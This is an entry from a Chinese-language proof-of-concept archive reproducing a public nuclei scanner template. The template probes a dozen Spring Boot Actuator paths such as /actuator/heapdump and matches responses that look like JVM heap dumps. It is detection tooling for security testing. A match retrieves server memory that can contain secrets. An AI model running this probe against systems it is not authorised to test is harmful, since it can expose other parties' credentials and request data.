---
title: 'springboot-heapdump: Spring Boot Actuator - Heap Dump Detection'
cve: ''
severity: 高危
type: ''
vendor: spring-boot-actuator-logview_project
product: Spring Boot Actuator
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/springboot/springboot-heapdump.yaml
biupoc_url: https://poc.biu.life/ti/owd4cDIMAFrzq-hd2oOzWiVicOtz5GnO63X03Raj8BJcWSe9zxc5_MiN-Y-0U79eq1BPcNeF4xqS_gTbfj4IF-rOd69AT8eO_FHTm0bRKLA
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/springboot/springboot-heapdump.yaml
- https://docs.spring.io/spring-boot/api/rest/actuator/heapdump.html
- https://nawardrox.medium.com/analyzing-java-heap-dump-vulnerabilities-in-spring-boot-applications-5e18d16314c2
- https://www.wiz.io/blog/spring-boot-actuator-misconfigurations
- https://stackoverflow.com/questions/72895291/spring-boot-actuator-not-showing-the-heap-dump-option
- https://device-insight.com/en/developers-blog/fetching-heap-dump-spring-boot-k8s/
- https://portswigger.net/bappstore/a348d765704c42d39dc4a4bdfb439ff0
- https://nvd.nist.gov/vuln/detail/cve-2025-48927
- https://infosecwriteups.com/actuator-unleashed-a-guide-to-finding-and-exploiting-spring-boot-actuator-endpoints-29252dcd9d79
- https://www.baeldung.com/spring-boot-actuators
---

# springboot-heapdump: Spring Boot Actuator - Heap Dump Detection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/owd4cDIMAFrzq-hd2oOzWiVicOtz5GnO63X03Raj8BJcWSe9zxc5_MiN-Y-0U79eq1BPcNeF4xqS_gTbfj4IF-rOd69AT8eO_FHTm0bRKLA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Spring Boot Actuator
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

A Spring Boot Actuator heap dump was detected. A heap dump is a snapshot of JVM memory, which could expose environment variables and HTTP requests.

## PoC

```yaml
id: springboot-heapdump

info:
  name: Spring Boot Actuator - Heap Dump Detection
  author: that_juan_,dwisiswant0,wdahlenb,laurashalmaev
  severity: critical
  description: |
    A Spring Boot Actuator heap dump was detected. A heap dump is a snapshot of JVM memory, which could expose environment variables and HTTP requests.
  reference:
    - https://github.com/pyn3rd/Spring-Boot-Vulnerability
  metadata:
    max-request: 24
  tags: springboot,exposure,misconfig,vuln

variables:
  str: "{{rand_base(6)}}"

http:
  - raw:
      - |
        GET /{{str}} HTTP/1.1
        Host: {{Hostname}}

      - |
        GET /{{path}} HTTP/1.1
        Host: {{Hostname}}

    payloads:
      path:
        - heapdump
        - actuator/heapdump
        - bbo-admin/heapdump
        - bbo-admin/actuator/heapdump
        - bbo-rest/heapdump
        - bbo-rest/actuator/heapdump
        - bbo-search/heapdump
        - bbo-search/actuator/heapdump
        - bbo-token/heapdump
        - bbo-token/actuator/heapdump
        - bbo-vin/heapdump
        - bbo-vin/actuator/heapdump

    attack: batteringram
    stop-at-first-match: true

    max-size: 2097152

    matchers-condition: or
    matchers:
      - type: dsl
        dsl:
          - "!contains(hex_encode(body_1), '1f8b080000000000')"
          - "contains(hex_encode(body_2), '1f8b080000000000')"
        condition: and

      - type: dsl
        dsl:
          - "contains(hex_encode(body_2), '4a4156412050524f46494c45')"
          - "contains(hex_encode(body_2), '4850524f46')"
        condition: or
# digest: 4a0a00473045022100f3b378e79c8c92aa72f82054926f3dc2b0eede03e3651e8565b8a6039740aa4d022052cea7c06c30cd92c286ab3e47f760db27d34f7b50858ebeb0857d6651af6dc2:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_springboot-heapdump-spring-boot-actuator-heap-dump-detection.yaml`](../../pocs/2025/2025_springboot-heapdump-spring-boot-actuator-heap-dump-detection.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/springboot/springboot-heapdump.yaml
- https://docs.spring.io/spring-boot/api/rest/actuator/heapdump.html
- https://nawardrox.medium.com/analyzing-java-heap-dump-vulnerabilities-in-spring-boot-applications-5e18d16314c2
- https://www.wiz.io/blog/spring-boot-actuator-misconfigurations
- https://stackoverflow.com/questions/72895291/spring-boot-actuator-not-showing-the-heap-dump-option
- https://device-insight.com/en/developers-blog/fetching-heap-dump-spring-boot-k8s/
- https://portswigger.net/bappstore/a348d765704c42d39dc4a4bdfb439ff0
- https://nvd.nist.gov/vuln/detail/cve-2025-48927
- https://infosecwriteups.com/actuator-unleashed-a-guide-to-finding-and-exploiting-spring-boot-actuator-endpoints-29252dcd9d79
- https://www.baeldung.com/spring-boot-actuators
